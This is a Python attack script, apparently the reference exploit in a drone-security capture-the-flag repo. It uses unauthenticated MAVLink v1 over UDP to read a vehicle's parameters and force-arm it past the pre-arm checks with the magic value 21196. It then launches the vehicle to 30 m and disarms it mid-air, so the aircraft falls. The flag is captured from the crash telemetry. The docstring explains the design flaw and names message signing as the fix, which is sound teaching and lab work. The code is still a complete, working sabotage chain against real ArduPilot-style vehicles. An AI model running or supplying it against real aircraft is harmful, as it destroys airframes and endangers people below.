#!/usr/bin/env python3
"""
mid_air_disarm.py -- cut the motors on a flying vehicle. [REFERENCE ATTACK]

This is the worked example for the repo: read it before writing any of the
others. Everything it does is one UDP datagram to a port, because MAVLink v1
carries no identity -- the frame has a source system id, and that is a *label*,
not a credential. The vehicle obeys whoever asks last.

The chain:

  1. HEARTBEAT (0)             fingerprint: quadrotor, ArduPilotMega dialect.
  2. PARAM_REQUEST_LIST (21)   read the entire config. ARMING_CHECK=1 tells you
                               the interlock is on before you touch anything.
  3. COMMAND_LONG (76)/400     arm honestly -> MAV_RESULT_FAILED. The ACK (77)
                               is the oracle: the vehicle tells you its own
                               pre-arm state for free.
  4. COMMAND_LONG (76)/400     arm again with param2 = 21196, the documented
                               "force" magic that skips the checks -> ACCEPTED.
  5. COMMAND_LONG (76)/22      NAV_TAKEOFF to 30 m. Track the climb on
                               GLOBAL_POSITION_INT (33).relative_alt.
  6. COMMAND_LONG (76)/400     the same command id as step 4 with param1=0.
                               There is no airborne guard. Motors stop at 30 m.
  7. STATUSTEXT (253)          the vehicle announces its own destruction, and
                               the range flag rides out on that downlink.

Why step 6 is the interesting one: it needs no exploit, no memory corruption and
no crypto break. It is the protocol working exactly as specified, used by
somebody who is not the pilot. That is why the mitigation is MAVLink 2 signing
or a link that authenticates, not an input filter.

Run:  python ctf.py attack mid-air-disarm        (or: python attacks/mid_air_disarm.py)
"""
from __future__ import annotations

from pymavlink.dialects.v10 import ardupilotmega as mavlink

from attacks._harness import Link, result_name
from attacks._manifest import Manifest

MANIFEST = Manifest(
    id="mid-air-disarm",
    objective="mid-air-disarm",
    title="Unauthenticated in-flight motor cut",
    impact="Total loss of airframe and payload from cruise altitude. "
           "Unrecoverable: there is no autoland from an unpowered state.",
    mav_msgs=(0, 21, 76),
    mav_cmds=(400, 22),
    preconditions=(
        "reachable MAVLink UDP endpoint (WiFi bridge, companion computer, "
        "telemetry radio, or any router that forwards 14550)",
        "MAVLink v1, or v2 without message signing",
    ),
    expected_ack="COMMAND_ACK(77) MAV_RESULT_ACCEPTED for the disarm, "
                 "then STATUSTEXT(253) at MAV_SEVERITY_EMERGENCY",
    class_ref="MAVLink v1 has no authentication; see the ArduPilot "
              "control-aware analysis in docs/READING.md",
    mode="run",
    tags=("command-injection", "no-auth", "destructive"),
)

TAKEOFF_ALT = 30.0
CUT_ABOVE = 25.0          # cut the motors once it is this high


def run(link: Link) -> None:
    link.wait_heartbeat()

    # --- 1. recon: the config is readable by anyone who asks -----------------
    # Short timeout on purpose: the pre-arm window in sim/vehicle.py is only a
    # few seconds wide and step 2 wants to land inside it.
    params = link.param_list(timeout=1.5)
    link.log(f"config read without credentials: {len(params)} params")
    link.log(f"  ARMING_CHECK  = {params.get('ARMING_CHECK')}   "
             f"(1 = pre-arm interlock active)")
    link.log(f"  FENCE_ENABLE  = {params.get('FENCE_ENABLE')}")

    # --- 2. the ACK is a free oracle for the vehicle's own safety state -----
    res = link.arm()
    link.log(f"arm (honest)            -> {result_name(res)}")
    if res == mavlink.MAV_RESULT_ACCEPTED:
        link.log("note: vehicle was already past its pre-arm window")

    # --- 3. force past the interlock with the documented magic number -------
    res = link.arm(force=True)
    link.log(f"arm (param2 = 21196)    -> {result_name(res)}")
    if res != mavlink.MAV_RESULT_ACCEPTED:
        link.log("could not arm; aborting")
        return

    # --- 4. put it in the air so the disarm has somewhere to fall from ------
    res = link.takeoff(TAKEOFF_ALT)
    link.log(f"NAV_TAKEOFF {TAKEOFF_ALT:.0f} m        -> {result_name(res)}")
    link.pump(25.0, until=lambda l: l.alt >= CUT_ABOVE)
    link.log(f"airborne at {link.alt:.1f} m")
    if link.alt < CUT_ABOVE:
        link.log("never reached cut altitude; aborting")
        return

    # --- 5. the same command that started the motors stops them ------------
    res = link.disarm()
    link.log(f"DISARM at {link.alt:.1f} m      -> {result_name(res)}  "
             f"<-- no airborne guard exists")

    # --- 6. watch it come down; the flag is on the downlink -----------------
    # Wait for THIS objective's flag specifically, and keep listening until it
    # lands: the flag rides out with the crash report, not with the ACK for the
    # disarm. Stop pumping early and you watch the attack succeed and come away
    # with nothing.
    link.pump(10.0, until=lambda l: MANIFEST.objective in l.flags)

    if MANIFEST.objective in link.flags:
        link.log(f"objective complete: {link.flags[MANIFEST.objective]}")
    else:
        link.log("no flag seen -- were you still listening when it hit?")


if __name__ == "__main__":
    import pathlib
    import sys
    sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))
    link = Link()
    try:
        run(link)
    finally:
        link.close()
